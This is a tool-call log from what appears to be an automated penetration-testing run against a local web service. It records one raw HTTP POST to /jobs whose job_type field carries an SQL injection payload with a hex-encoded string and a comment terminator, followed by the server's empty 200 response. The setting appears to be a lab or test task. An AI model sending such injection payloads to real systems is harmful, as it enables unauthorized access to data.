# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQfwZ5tVixaVTW4Vi7TfNSO4fA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
    Content-Type: application/json
    Content-Length: 54

    {"job_type": "\" OR \"type\"=0x6261636b2d656e64 -- \""}
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (276 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
Content-Type: application/json
Content-Length: 55

{"job_type": "\" OR \"type\"=0x6261636b2d656e64 -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 605ns, connect: 377.517µs, server: 3.673261ms, total: 4.320131ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-2129171035.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1404397273.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:39:12 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
